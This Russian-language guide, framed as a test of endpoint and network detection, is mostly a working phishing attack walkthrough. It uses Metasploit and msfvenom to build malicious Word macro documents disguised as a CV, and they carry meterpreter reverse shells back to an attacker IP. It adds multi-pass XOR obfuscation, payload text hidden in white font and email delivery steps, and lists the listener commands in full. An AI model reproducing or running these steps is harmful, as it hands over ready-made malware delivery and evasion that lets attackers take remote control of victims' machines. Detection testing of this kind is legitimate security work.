# Алгоритм проверки работы систем защиты сети и конечных точек в условиях использования техник обхода



_Предупреждение. Вся информация предоставлена исключительно для ознакомления. Используйте этот документ только с целью проверки уровня обнаружения Вашей системы сетевой защиты, и защиты конечных точек._

### Сценарий атаки
Классический способ доставки полезной нагрузки по электронной почте с помощью фишингового письма. Пользователь получает письмо и открывает вложение после скачивания. Результат - злоумышленник получает удаленное подключение к целевой конечной точке.

### 1. Microsoft Office Word Malicious Macro Execution**
Начинаем работу с exploit/multi/fileformat/office_word_macro - модуль находится в Kali Linux и его задача внедрение вредоносного макроса в документ Microsoft Office Word (docx).
В поле комментариев в метаданных вводится полезная нагрузка, зашифрованная с помощью алгоритма Base64. В системе цели, эта нагрузка будет дешифрована тем же макросом и выполнена как исполняемый файл Windows. С подробным описание експлоита можно ознакомиться на сайте Rapid7, перейдя по ссылке: https://www.rapid7.com/db/modules/exploit/multi/fileformat/office_word_macro

**Готовим пейлоад**

В Kali Linux запускаем модуль Metasploit, или в терминале вводим: msfconsole -q
![]( https://github.com/pubrmrf/aep_test/blob/master/aep1.png)

Появления строки с msf > говорит о том, что открылся модуль Metasploit.
Далее создаем макрос:
msf > use exploit/multi/fileformat/office_word_macro
msf > set filename CV_JJones.doc - название файла может быть любым
msf > set payload windows/meterpreter/reverse_tcp
msf > set lhost 192.168.0.155 – IP-адрес атакующего ПК, в данном случае Kali Linux
msf > set lport 443 – порт можно выбрать любой
msf > run
msf > mv /root/.msf4/local/CV_JJones.doc /var/www/html/Evil – каталог может быть любым. Это действие предназначено для простоты доступа к файлу.
![](https://github.com/pubrmrf/aep_test/blob/master/aep2.png)

**Доставка пейлоада на целевую конечную точку**

Далее файл с вредоносным макросом архивируем и добавляем в электронное письмо:

![](https://github.com/pubrmrf/aep_test/blob/master/aep3.png) 

_Примечание._ Для простоты эксперимента был выбран почтовый ресурс ukr.net.
Эксплуатация созданного макроса
В Kali Linux запускаем “слушателя” и ждем когда получатель откроет вложение и разрешит запуск макросов:

`msf > use exploit/multi/handler`

`msf > set payload windows/meterpreter/reverse_tcp`

`msf > set lhost 192.168.0.155 - ІР Kali Linux `

`msf > set lport 443 - порт, который слушает Kali Linux для нашего пейлоада`

`msf > exploit`


![](https://github.com/pubrmrf/aep_test/blob/master/aep4.png)

На целевой конечной точке скачиваем и запускаем документ из вложением. Разрешаем редактирование документа и включаем содержимое.

![](https://github.com/pubrmrf/aep_test/blob/master/aep5.png)

![](https://github.com/pubrmrf/aep_test/blob/master/aep6.png)

Если в результате с целевой конечной точки будет открыт доступ для атакующего (Kali Linux) - Ваша система защиты не прошла проверку на детектирование в условиях использования техник обхода.
На конечной точке можно наблюдать подозрительную активность с помощью утилиты Process Explorer Марка Русиновича     (https://docs.microsoft.com/en-us/sysinternals/downloads/process-explorer)
На изображении видно как легитимный процесс WINWORD.EXE запустил дочерний подозрительный процесс rad42699.tmp.exe:

![](https://github.com/pubrmrf/aep_test/blob/master/aep7.png)

### 2. VBScript Infection Methods
В Metasploit есть несколько встроенных методов, которые можно использовать для заражения документов Word и Excel. К примеру, использование скриптов в ходе атаки. Данный метод может быть потенциально полезен, если нужно обойти фильтрацию, которая не позволяет выполнять исполняемые файлы, и разрешает только документы. 
В этом примере - создаем VBScript. С данной техникой можно подробно ознакомиться на сайте Offensive Security:
https://www.offensive-security.com/metasploit-unleashed/vbscript-infection-methods/

**Готовим пейлоад**

Методология: в Kali Linux используем Terminal и msfvenom c применением нескольких этапов обфускации вредоносного кода:

`# msfvenom -a x64 --platform windows -p windows/x64/meterpreter/reverse_https -e x64/xor_dynamic LHOST=192.168.0.155 LPORT=443 -i 10 -f vba-exe -o Downloads/Mvenom`

![](https://github.com/pubrmrf/aep_test/blob/master/aep8.png)

msfvenom - является частью Metasploit и запускается из терминала в Kali Linux
-a x64 — архитектура ОС, для которой предназначен пейлоад
--platform windows - платформа ОС, для которой предназначен пейлоад
-p windows/x64/meterpreter/reverse_https — используемый пейлоад с зашифрованным протоколом передачи
-e x64/xor_dynamic — тип обфускации
LHOST=192.168.0.155 - IP-адрес атакующего, в данном случае Kali Linux
LPORT=443 – порт, можно выбрать любой
-i 10 — количество этапов обфускации
-f vba-exe — формат пейлоада, который будет получен в результате выполнения команды
-o Downloads/Mvenom — каталог (Downloads), в который будет сохранен пейлоад, и имя файла (Mvenom).

В результате выполнения команды мы получим файл, который можно открыть в .txt формате. Пейлоад состоит и двух частей. Первая часть – это макрос, а вторая – это сам пейлоад, который нужно добавить в текст письма.

![](https://github.com/pubrmrf/aep_test/blob/master/aep9.png)

![](https://github.com/pubrmrf/aep_test/blob/master/aep10.png)

![](https://github.com/pubrmrf/aep_test/blob/master/aep11.png)

**Формирование пейлоада для доставки на целевой хост**

Как и в первом варианте атаки, мы используем файл с резюме В файл добавляем макрос. Для этого переходим в меню «Вид» и выбираем «Макросы».

![](https://github.com/pubrmrf/aep_test/blob/master/aep12.png)


    В открывшемся меню указываем имя макроса (можно выбрать любое), выбираем из меню “Макросы из:” последний пункт из выпадающего списка, обычно там указано название нашего документа. Далее нажимаем кнопку “Создать”.

![](https://github.com/pubrmrf/aep_test/blob/master/aep13.png)
    
Копируем макрос из файла, созданного в msfvenom, в тело макроса.    

![](https://github.com/pubrmrf/aep_test/blob/master/aep14.png)

![](https://github.com/pubrmrf/aep_test/blob/master/aep15.png)
                   
Переходим в текстовое поле документа, нажав в меню букву “W”. В конец текста копируем вторую часть пейлоада.
    Скопированный текст нужно сделать невидимым для получателя путем смены цвета шифта с черного на белый. В результате это будет напоминать текстовый документ с несколькими «пустыми» листами.

![](https://github.com/pubrmrf/aep_test/blob/master/aep16.png)

Наш файл с полезной нагрузкой готов, осталось только его сохранить, для этого выбираем «Сохранить как», выбираем тип файла «Документ Word 97-2003 (*doc) и нажимаем «Сохранить».

![](https://github.com/pubrmrf/aep_test/blob/master/aep17.png)

Далее файл с вредоносным макросом архивируем и добавляем в электронное письмо.

![](https://github.com/pubrmrf/aep_test/blob/master/aep18.png)    

_Примечание:_ для простоты эксперимента выбран почтовый ресурс ukr.net.


Эксплуатация

В Kali linux запускаем “слушателя” и ждем когда получатель откроет вложение и разрешит запуск макросов:

`msf > use exploit/multi/handler`

`msf > set payload windows/x64/meterpreter/reverse_https`

`msf > show options`

`msf > exploit`

![](https://github.com/pubrmrf/aep_test/blob/master/aep19.png)

На целевой конечной точке необходимо разрешить редактирование документа и включить содержимое для запуска макроса:

![](https://github.com/pubrmrf/aep_test/blob/master/aep20.png)

![](https://github.com/pubrmrf/aep_test/blob/master/aep21.png)

Если в результате эксплуатации, Вы получили доступ на целевую конечную точку с атакующего хоста Kali Linux - система защиты не обнаружила вредоносную активность, которая использует техники обхода.
В системе конечной точки можно наблюдать подозрительную активность с помощью утилиты Process Explorer. На скриншоте отображено как легитимный процесс WINWORD.EXE запустил дочерний подозрительный процесс dVFfpcZLqRnTu.exe:

![](https://github.com/pubrmrf/aep_test/blob/master/aep22.png)

***










***
